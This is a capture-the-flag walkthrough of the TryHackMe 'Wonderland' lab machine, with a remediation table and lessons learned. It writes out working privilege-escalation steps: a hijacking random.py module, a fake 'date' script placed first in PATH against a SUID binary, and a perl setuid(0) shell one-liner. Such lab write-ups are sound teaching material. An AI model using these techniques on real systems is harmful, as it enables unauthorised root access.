# TryHackMe — Wonderland

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **OS** | Linux (Ubuntu) |
| **Date** | 2026-11-29 / 2026-11-30 |
| **Skills** | Nested directory enumeration, steganography (steghide), credentials in HTML source, Python library hijacking, custom SUID binary analysis, PATH hijacking, Linux capabilities (`cap_setuid` on perl) |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

Three user-to-user jumps before root, each with a different technique.

1. A hint hidden in an image (steghide, no passphrase) points to a nested web path. Its HTML source holds **alice**'s SSH credentials.
2. alice can run a Python script as **rabbit** with sudo. The script imports `random`, and Python looks for modules in the script's directory first. A fake `random.py` gives a shell as rabbit.
3. rabbit owns a custom SUID binary that calls `date` without a full path. A fake `date` earlier in `$PATH` gives a shell as **hatter**, whose password sits in his home.
4. `perl` has the `cap_setuid` capability. One line of Perl sets the UID to 0: **root**.

The flags are swapped: `root.txt` is in alice's home and `user.txt` is in `/root`.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
nmap -p 22,80 -sV -sC -oN serveis.txt <TARGET>
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Follow the white rabbit.
```

The web server is written in Go, so there is no PHP to look for.

**Environment issue:** right after the first scan, every port turned `filtered`, and stayed that way on three fresh machines. `tun0` was up, the route went through it, the TryHackMe access page showed the connection as active, and a new `.ovpn` file changed nothing. I switched to the **AttackBox**, which sits inside TryHackMe's network, and everything answered at once. When its free daily time ran out, I stopped and finished the next day over my own VPN, which worked again.

## 2. Web enumeration

```bash
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

```
/img                  (Status: 301) [Size: 0] [--> img/]
/index.html           (Status: 301) [Size: 0] [--> ./]
/r                    (Status: 301) [Size: 0] [--> r/]
```

`Size: 0` is the size of the redirect, not of the page behind it.

- `/` and `/r/` only show quotes from *Alice in Wonderland*. The HTML source has nothing extra.
- `/img/` lists three images. One is on the home page; the other two are not linked anywhere.

**Dead end:** I added `-x php` out of habit, although nmap had already said the server is Go. It cost little with a small wordlist, but extensions should follow what recon found.

## 3. Steganography

Each tool, from the fastest to the most specific:

```bash
file *               # all three are what their extension says (2 JPG, 1 PNG)
exiftool *           # only standard Photoshop metadata
for f in *; do echo "== $f"; strings "$f" | tail -5; done   # nothing after the end of each file
binwalk *            # only the Photoshop thumbnail, XMP and preview inside alice_door.jpg
```

`binwalk` shows several JPEGs and an XML block inside `alice_door.jpg`. They match `exiftool`: the JPEG at offset 332 is the Photoshop thumbnail (`Thumbnail Offset: 332`), and the XML is the XMP metadata. Nothing hidden.

steghide only works on JPG and BMP, one file at a time:

```
$ steghide info white_rabbit_1.jpg
Enter passphrase:
  embedded file "hint.txt":
    size: 22.0 Byte
    encrypted: rijndael-128, cbc
    compressed: yes
```

```bash
steghide extract -sf white_rabbit_1.jpg     # empty passphrase
cat hint.txt                                # follow the r a b b i t
```

**Dead end:** I read the passphrase prompt on `alice_door.jpg` as a sign that it held data. steghide asks for a passphrase on every JPG. What matters is the answer after it.

## 4. Foothold — alice

The hint spells out the path, one letter per directory: `/r/` already existed, so the full path is `/r/a/b/b/i/t/`. Gobuster doesn't go into new directories on its own, which is why it stopped at `/r`.

The page shows another quote and the text "Open the door and enter wonderland". The **HTML source** has a credential in `user:password` form that is not displayed on the page:

```
alice:<redacted>
```

```bash
ssh alice@<TARGET>
```

alice's home holds a `root.txt` that alice can't read, and a Python script, `walrus_and_the_carpenter.py`, owned by root, that alice can read but not modify.

## 5. Lateral movement — alice → rabbit (Python library hijacking)

```
alice@wonderland:~$ sudo -l
User alice may run the following commands on wonderland:
    (rabbit) /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py
```

alice can run **that exact command** as rabbit, nothing else. The script prints ten random lines of a poem:

```python
import random
poem = """..."""
for i in range(10):
    line = random.choice(poem.split("\n"))
```

The script can't be changed, but it **imports** `random`. Python searches `sys.path` in order, and the first entry is the script's own directory:

```bash
python3.6 -c 'import sys; print(sys.path)'
# ['', '/usr/lib/python36.zip', '/usr/lib/python3.6', ...]
```

The script lives in `/home/alice`, where alice can write. A `random.py` there is loaded before the real one:

```python
# /home/alice/random.py
import os
os.system("/bin/bash")
```

```
alice@wonderland:~$ sudo -u rabbit /usr/bin/python3.6 /home/alice/walrus_and_the_carpenter.py
rabbit@wonderland:~$ whoami
rabbit
```

## 6. Lateral movement — rabbit → hatter (PATH hijacking)

```
rabbit@wonderland:/home/rabbit$ ls -la
-rwsr-sr-x 1 root   root   16816 May 25  2020 teaParty
```

A custom binary, SUID and SGID, owned by root. Running it:

```
Welcome to the tea party!
The Mad Hatter will be here soon.
Probably by Sun, 29 Nov 2026 19:35:24 +0000
Ask very nicely, and I will give you some tea while you wait for him
```

`strings` is not installed on the target, so I copied the binary to `/tmp`, pulled it over SSH as alice, and read it on my machine:

```bash
# on the target, as rabbit
cp teaParty /tmp/
# on my machine
scp alice@<TARGET>:/tmp/teaParty .
strings teaParty
```

```
setuid
setgid
system
...
/bin/echo -n 'Probably by ' && date --date='next hour' -R
```

`system()` passes that line to a shell. `echo` is called with its full path, but `date` is not, so the shell looks for it in `$PATH`, in order. `$PATH` belongs to whoever runs the program:

```bash
cd /tmp
printf '#!/bin/bash\n/bin/bash\n' > date
chmod +x /tmp/date
export PATH=/tmp:$PATH
cd /home/rabbit && ./teaParty
```

```
Probably by hatter@wonderland:/home/rabbit$ whoami
hatter
```

**hatter**, not root: the binary drops to hatter with `setuid()` and `setgid()` before calling `system()`, which is why those two functions appear in `strings`.

```
hatter@wonderland:/home/hatter$ cat password.txt
<redacted>
```

That shell was inherited from rabbit's process, so I used the password to log in again over SSH and get a clean session.

```bash
ssh hatter@<TARGET>
```

## 7. Privilege escalation — capabilities

```
hatter@wonderland:~$ sudo -l
Sorry, user hatter may not run sudo on wonderland.
```

The SUID list is a standard Ubuntu one (`at`, `pkexec`, `passwd`, `su`, `mount`...). The next place to look is **capabilities**, which give a binary a specific part of root's power instead of all of it:

```
hatter@wonderland:~$ getcap -r / 2>/dev/null
/usr/bin/perl5.26.1 = cap_setuid+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/perl = cap_setuid+ep
```

`mtr-packet` needs raw sockets for traceroute, which is normal. `cap_setuid` on an interpreter is not: Perl can set its own UID to 0. GTFOBins → perl → Capabilities:

```bash
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh"'
```

```
# whoami
root
```

```bash
find / -name user.txt 2>/dev/null     # /root/user.txt
cat /root/user.txt                    # <redacted>
cat /home/alice/root.txt              # <redacted>
```

As hatter, the same `find` returned nothing, because `/root` wasn't readable yet.

## Attack chain

```
nmap → 80 (Go) → gobuster → /img + /r
     → steghide white_rabbit_1.jpg (empty passphrase) → "follow the r a b b i t"
     → /r/a/b/b/i/t/ → HTML source → alice over SSH
     → sudo (rabbit) python3.6 script → import random → /home/alice/random.py → rabbit
     → SUID teaParty → system("... date ...") → /tmp/date + PATH → hatter → password.txt → SSH
     → getcap → perl cap_setuid → setuid(0) → root
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Credentials in the HTML source of a public page | Never put credentials in client-side code; anything sent to the browser is public |
| Hidden data in an image with no passphrase | Not a control: steganography without a secret is just obscurity |
| sudo rule runs a script from a directory the user can write to | Keep scripts run through sudo in root-owned directories the user can't write to, and run them with `python3 -I`, which leaves the script's directory out of `sys.path` |
| SUID binary calls `date` without a full path through `system()` | Use absolute paths (`/bin/date`), reset `PATH` inside the program, and avoid `system()` in privileged code |
| Plaintext password in a user's home | Don't store passwords in files; use a password manager |
| `cap_setuid` on perl | Remove it (`setcap -r /usr/bin/perl`); interpreters should never hold capabilities |

## Lessons learned

- **Pick wordlists and extensions from what recon found**: directory lists for gobuster (never rockyou), no `.php` on a Go server.
- **A 301 with `Size: 0` is a redirect.** Open the destination.
- **steghide always asks for a passphrase.** Read the answer, not the prompt.
- **`strings * | tail` only shows the end of the last file.** Loop over the files instead.
- **If a script can't be modified, look at what it loads.** Python imports from the script's own directory first.
- **A command without a full path inside `system()` can be hijacked through `$PATH`.**
- **SUID owned by root doesn't always mean root**: the program can drop to another user first. `strings` shows `setuid`/`setgid`.
- **After SUID, check capabilities** with `getcap -r /`.
- **When the VPN fails on several fresh machines, switch to the AttackBox early.** I spent 25 minutes on troubleshooting first.
